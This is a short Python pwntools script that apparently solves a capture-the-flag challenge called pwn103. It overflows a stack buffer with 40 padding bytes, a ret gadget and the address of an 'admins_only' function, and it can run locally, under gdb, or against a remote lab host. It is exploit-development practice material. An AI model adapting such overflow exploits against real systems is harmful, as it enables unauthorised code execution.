from pwn import *

p = process("./pwn103-1644300337872.pwn103")
elf = ELF('./pwn103-1644300337872.pwn103')

if "d" in sys.argv:
    gdb.attach(p)
    pause()


if "r" in sys.argv:
    p = remote("10.113.188.197", 9003)


p.sendline(b"3")
ret_addr = 0x0000000000401016


payload = b"a" * 40
payload += p64(ret_addr)
payload += p64(elf.sym.admins_only)

p.sendline(payload)
p.interactive()
